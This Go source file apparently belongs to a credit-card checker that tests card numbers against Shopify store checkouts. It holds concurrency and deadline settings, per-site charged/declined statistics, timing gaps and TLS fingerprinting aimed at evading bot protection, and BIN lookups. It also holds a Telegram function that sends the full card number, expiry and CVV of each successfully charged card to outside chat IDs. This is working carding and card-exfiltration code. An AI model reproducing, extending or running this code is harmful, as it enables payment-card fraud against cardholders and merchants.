package main

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"net/http"
	"os"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

// opsEnvInt reads an integer from the environment.
//
// A missing, unparsable or non-positive value is ignored: the default is
// kept, so a typo in the deployment can never take the checker down.
func opsEnvInt(name string, def int) int {
	raw := strings.TrimSpace(os.Getenv(name))
	if raw == "" {
		return def
	}
	v, err := strconv.Atoi(raw)
	if err != nil || v <= 0 {
		return def
	}
	return v
}

// cardDeadline is the wall-clock budget of one per-card request. It must stay
// below the platform's HTTP request timeout (Heroku router: 30 s), otherwise
// the router kills the connection while the worker is still busy. Overridable
// with CARD_DEADLINE_SECONDS.
var cardDeadline = 50 * time.Second

// gateWait is how long a request may wait for a free worker slot before the
// API answers 503. A short wait absorbs bursts and prevents an instant
// reject storm while staying under the platform request timeout.
// Overridable with GATE_WAIT_MS.
var gateWait = 3 * time.Second

// init applies the environment overrides and creates the semaphores.
//
// The semaphores cannot be plain var initialisers: their size depends on a
// value that is only known after the environment has been read.
func init() {
	maxWorkers = opsEnvInt("SHOPMOD_MAX_WORKERS", opsEnvInt("MAX_WORKERS", maxWorkers))
	batchWorkers = opsEnvInt("SHOPMOD_BATCH_WORKERS", opsEnvInt("BATCH_WORKERS", batchWorkers))
	workerSem = make(chan struct{}, maxWorkers)
	if cfg.PCIMaxConcurrent <= 0 {
		cfg.PCIMaxConcurrent = maxWorkers
	}
	pciSemaphore = make(chan struct{}, cfg.PCIMaxConcurrent)

	if v := opsEnvInt("SHOPMOD_CARD_DEADLINE_SECONDS", opsEnvInt("CARD_DEADLINE_SECONDS", int(cardDeadline/time.Second))); v > 0 {
		cardDeadline = time.Duration(v) * time.Second
	}
	if v := opsEnvInt("SHOPMOD_GATE_WAIT_MS", opsEnvInt("GATE_WAIT_MS", int(gateWait/time.Millisecond))); v > 0 {
		gateWait = time.Duration(v) * time.Millisecond
	}

	log.Printf("[api] transport=%s limits: max_workers=%d batch_workers=%d pci_sem=%d card_deadline=%s gate_wait=%s retries=%d tls_insecure=%v allow_direct=%v",
		transportBuild, maxWorkers, batchWorkers, cap(pciSemaphore), cardDeadline, gateWait, cfg.MaxRetries, cfg.TLSInsecure, cfg.AllowDirect)
	if transportBuild == "stdlib-fhttp" {
		log.Printf("[api] WARNING: stdlib-fhttp build has no TLS fingerprinting; use -tags bogdanfinn or -tags heroku for bot-protected stores")
	}
}

// opsSleepCtx waits for d and returns true, or returns false as soon as ctx
// is done. The card pipeline uses it for the deliberate human gaps and the
// retry back-offs, so a cancelled card stops waiting instead of sleeping out
// the rest of its deadline.
func opsSleepCtx(ctx context.Context, d time.Duration) bool {
	if d <= 0 {
		return ctx.Err() == nil
	}
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-t.C:
		return true
	case <-ctx.Done():
		return false
	}
}

// cardTailReserve is the slice of the card budget kept back for writing the
// final response and unwinding goroutines. Waits in the late submit/poll stage
// are clamped to the time left after this reserve so a slow receipt cannot turn
// into a handler timeout (which would look like a fake decline).
const cardTailReserve = 2 * time.Second

// ctxBudgetRemaining returns how much of ctx's deadline is left after keeping
// reserve. It returns 0 when the budget is already spent, and a large value for
// contexts without a deadline.
func ctxBudgetRemaining(ctx context.Context, reserve time.Duration) time.Duration {
	deadline, ok := ctx.Deadline()
	if !ok {
		return time.Hour
	}
	left := time.Until(deadline) - reserve
	if left <= 0 {
		return 0
	}
	return left
}

// opsSleepCtxBounded sleeps d but never past ctx's deadline minus reserve.
// Returns false when no usable budget remains or ctx is cancelled, so callers
// can take the "budget exhausted" branch instead of overshooting.
func opsSleepCtxBounded(ctx context.Context, d, reserve time.Duration) bool {
	if d <= 0 {
		return ctx.Err() == nil
	}
	left := ctxBudgetRemaining(ctx, reserve)
	if left <= 0 {
		return false
	}
	if d > left {
		return false
	}
	return opsSleepCtx(ctx, d)
}

// opsAbortResult is the contract-safe result of a card run that was stopped by
// its own deadline (or by the caller going away).
//
// The caller-facing display collapses to CARD_DECLINED through
// displayResponseFor; the reason travels on Response ("timeout" / "cancelled")
// so logs and /debug can tell the two apart, and Message carries it through
// buildResult. No engine or transport string is ever reported as a verdict.
func opsAbortResult(ctx context.Context, gateway, price, currency string) CheckResult {
	reason := "timeout"
	if errors.Is(ctx.Err(), context.Canceled) {
		reason = "cancelled"
	}
	if gateway == "" {
		gateway = "Shopify Payments"
	}
	if price == "" {
		price = "0.00"
	}
	if currency == "" {
		currency = "USD"
	}
	return CheckResult{Success: false, Response: reason, Gateway: gateway, Price: price, Currency: currency}
}

// opsSitesDetailLimit caps the per-site breakdown of /stats.
const opsSitesDetailLimit = 200

// opsSiteDetail builds the per-site breakdown of /stats.
//
// The sites are sorted by their bad outcomes (declined + errors) so the
// worst offenders come first, and the list is capped so the response cannot
// explode on a large pool.
func opsSiteDetail() []map[string]any {
	snap := siteStatsSnapshot()
	out := make([]map[string]any, 0, len(snap))
	for url, st := range snap {
		out = append(out, map[string]any{
			"site":     url,
			"charged":  st.Charged,
			"approved": st.Approved,
			"declined": st.Declined,
			"errors":   st.Errors,
			"last_ts":  st.LastTS,
		})
	}
	sort.Slice(out, func(i, j int) bool {
		bi := out[i]["declined"].(int64) + out[i]["errors"].(int64)
		bj := out[j]["declined"].(int64) + out[j]["errors"].(int64)
		if bi != bj {
			return bi > bj
		}
		return out[i]["site"].(string) < out[j]["site"].(string)
	})
	if len(out) > opsSitesDetailLimit {
		out = out[:opsSitesDetailLimit]
	}
	return out
}

// opsMergeStats merges the global counters of statSnapshot() into the /stats
// payload. A key that is already present is never overwritten, so the
// semantics of the existing keys stay exactly as they are.
func opsMergeStats(payload map[string]any) map[string]any {
	for k, v := range statSnapshot() {
		if _, ok := payload[k]; ok {
			continue
		}
		payload[k] = v
	}
	return payload
}

// opsStatsPayload finishes the /stats payload: the global counters, the
// per-site breakdown and the pool sizes.
func opsStatsPayload(payload map[string]any) map[string]any {
	payload = opsMergeStats(payload)
	payload["sites_detail"] = opsSiteDetail()
	payload["sites_tracked"] = siteStatsTotal()
	payload["sites_evicted"] = len(deniedSites())
	return payload
}

// opsHealthPayload finishes the /health payload with the pool sizes.
func opsHealthPayload(payload map[string]any) map[string]any {
	payload["sites_tracked"] = siteStatsTotal()
	payload["sites_evicted"] = len(deniedSites())
	return payload
}

// opsTraceMaxBody is the largest response body kept in a trace (64 KB).
// Bigger bodies are dropped: they would blow up the /debug responses.
const opsTraceMaxBody = 64 * 1024

// opsTrace collects the raw response bodies of a single checkout run.
//
// The trace is only stored when the run fails, so the store holds failures
// only and /debug stays small.
type opsTrace struct {
	mu    sync.Mutex
	steps []apiDebugStep
}

// set records the body of one step.
//
// A step that is already known is replaced, so a trace always carries the
// latest body of a stage (the last poll, the last proposal). An empty body
// or a body bigger than opsTraceMaxBody is ignored.
func (t *opsTrace) set(name, body string) {
	if t == nil {
		return
	}
	body = strings.TrimSpace(body)
	if body == "" || len(body) > opsTraceMaxBody {
		return
	}
	t.mu.Lock()
	defer t.mu.Unlock()
	for i := range t.steps {
		if t.steps[i].Name == name {
			t.steps[i].Body = body
			t.steps[i].TS = time.Now()
			return
		}
	}
	t.steps = append(t.steps, apiDebugStep{Name: name, Body: body, TS: time.Now()})
}

// snapshot returns a copy of the collected steps.
func (t *opsTrace) snapshot() []apiDebugStep {
	if t == nil {
		return nil
	}
	t.mu.Lock()
	defer t.mu.Unlock()
	out := make([]apiDebugStep, len(t.steps))
	copy(out, t.steps)
	return out
}

// opsCardBin returns the first six digits of a card number.
func opsCardBin(cc string) string {
	digits := make([]byte, 0, 6)
	for i := 0; i < len(cc) && len(digits) < 6; i++ {
		if cc[i] >= '0' && cc[i] <= '9' {
			digits = append(digits, cc[i])
		}
	}
	return string(digits)
}

// opsTransportPrefixes mark a failure that never reached the Shopify
// GraphQL API: no body was received, so a trace would carry nothing but the
// error text.
var opsTransportPrefixes = []string{
	"TLS client error: ",
	"Proposal request failed: ",
	"Submit error: ",
	"Checkout error: ",
	"Cart add error: ",
	"Cart add HTTP ",
	"Cart add failed",
	"Poll: ",
	"HTTP ",
	"site error: ",
	"no products found",
	"no valid products with price > 0",
	"no physical products found",
}

// opsIsTransportFailure reports whether the failure is a plain transport
// error, i.e. the run never received a Shopify response body.
func opsIsTransportFailure(resp string) bool {
	r := strings.TrimSpace(resp)
	if r == "" {
		return true
	}
	for _, p := range opsTransportPrefixes {
		if strings.HasPrefix(r, p) {
			return true
		}
	}
	return false
}

// opsCaptureFailure stores the trace of a failed run in the debug store and
// logs the id of the new trace.
//
// A transport failure is skipped: no Shopify body was received, so the
// trace would carry nothing but the error text.
func opsCaptureFailure(site, cc, resp string, trace *opsTrace) {
	if opsIsTransportFailure(resp) {
		return
	}
	bin := opsCardBin(cc)
	steps := trace.snapshot()
	id := apiDbgSave(site, bin, resp, steps)
	log.Printf("[dbg] trace %s captured: site=%s bin=%s steps=%d err=%q",
		id, site, bin, len(steps), resp)
}

type BINInfo struct {
	Brand   string
	Type    string
	Level   string
	Bank    string
	Country string
	Flag    string
}

func binLookup(bin string) BINInfo {
	bin = strings.TrimSpace(bin)
	if len(bin) > 6 {
		bin = bin[:6]
	}
	if len(bin) < 6 {
		return binFallback
	}
	if v, ok := binCache.Load(bin); ok {
		return v.(BINInfo)
	}

	type attempt struct {
		url   string
		parse func([]byte) (BINInfo, bool)
	}
	attempts := []attempt{
		{
			"https://bins.antipublic.cc/bins/" + bin,
			func(b []byte) (BINInfo, bool) {
				var d map[string]interface{}
				if json.Unmarshal(b, &d) != nil {
					return binFallback, false
				}
				brand := fmt.Sprintf("%v", d["brand"])
				if brand == "" || brand == "<nil>" {
					return binFallback, false
				}
				return BINInfo{
					Brand: orDash(brand), Type: orDash(fmt.Sprintf("%v", d["type"])),
					Level: orDash(fmt.Sprintf("%v", d["level"])), Bank: orDash(fmt.Sprintf("%v", d["bank"])),
					Country: orDash(fmt.Sprintf("%v", d["country_name"])), Flag: orDash(fmt.Sprintf("%v", d["country_flag"])),
				}, true
			},
		},
		{
			"https://lookup.binlist.net/" + bin,
			func(b []byte) (BINInfo, bool) {
				var d map[string]interface{}
				if json.Unmarshal(b, &d) != nil {
					return binFallback, false
				}
				scheme := strings.ToUpper(fmt.Sprintf("%v", d["scheme"]))
				if scheme == "" || scheme == "<NIL>" {
					return binFallback, false
				}
				bankName := ""
				if bk, ok := d["bank"].(map[string]interface{}); ok {
					bankName = fmt.Sprintf("%v", bk["name"])
				}
				countryName, countryEmoji := "", "N/A"
				if co, ok := d["country"].(map[string]interface{}); ok {
					countryName = fmt.Sprintf("%v", co["name"])
					if em := fmt.Sprintf("%v", co["emoji"]); em != "" && em != "<nil>" {
						countryEmoji = em
					}
				}
				return BINInfo{
					Brand: scheme, Type: strings.ToUpper(fmt.Sprintf("%v", d["type"])),
					Level: orDash(fmt.Sprintf("%v", d["brand"])), Bank: orDash(bankName),
					Country: orDash(countryName), Flag: countryEmoji,
				}, true
			},
		},
	}

	stdClient := &http.Client{Timeout: 8 * time.Second}
	type result struct {
		info BINInfo
		ok   bool
	}
	ch := make(chan result, len(attempts))
	for _, a := range attempts {
		a := a
		go func() {
			resp, err := stdClient.Get(a.url)
			if err != nil {
				ch <- result{binFallback, false}
				return
			}
			defer resp.Body.Close()
			if resp.StatusCode != 200 {
				ch <- result{binFallback, false}
				return
			}
			b, _ := io.ReadAll(resp.Body)
			info, ok := a.parse(b)
			ch <- result{info, ok}
		}()
	}
	for range attempts {
		r := <-ch
		if r.ok {
			binCache.Store(bin, r.info)
			return r.info
		}
	}
	return binFallback
}

// Telegram notification (fire-and-forget)
func tgNotifyCharged(cc, mes, ano, cvv, gateway, price, currency, site string, bin BINInfo) {
	if tgBotToken == "" || len(tgChatIDs) == 0 {
		return
	}
	go func() {
		fire := "\U0001F525" // fire emoji
		var typeStr string
		if bin.Level != "" {
			typeStr = bin.Type + " - " + bin.Level
		} else {
			typeStr = bin.Type
		}
		text := fmt.Sprintf(
			fire+" <b>ORDER PLACED</b>\n\n"+
				"CC: <code>%s|%s|%s|%s</code>\n"+
				"BIN: <code>%s</code>\n"+
				"Brand: %s %s\n"+
				"Type: %s\n"+
				"Bank: %s\n"+
				"Country: %s\n\n"+
				"Gate: %s\n"+
				"Price: %s %s\n"+
				"Site: %s",
			cc, mes, ano, cvv,
			cc[:6],
			bin.Brand, bin.Flag,
			typeStr,
			bin.Bank, bin.Country,
			gateway, price, currency, site,
		)
		tgURL := "https://api.telegram.org/bot" + tgBotToken + "/sendMessage"
		stdClient := &http.Client{Timeout: 8 * time.Second}
		for _, cid := range tgChatIDs {
			payload, _ := json.Marshal(map[string]interface{}{
				"chat_id":              cid,
				"text":                 text,
				"parse_mode":           "HTML",
				"disable_notification": true,
			})
			resp, err := stdClient.Post(tgURL, "application/json", bytes.NewReader(payload))
			if err == nil {
				resp.Body.Close()
			}
		}
	}()
}
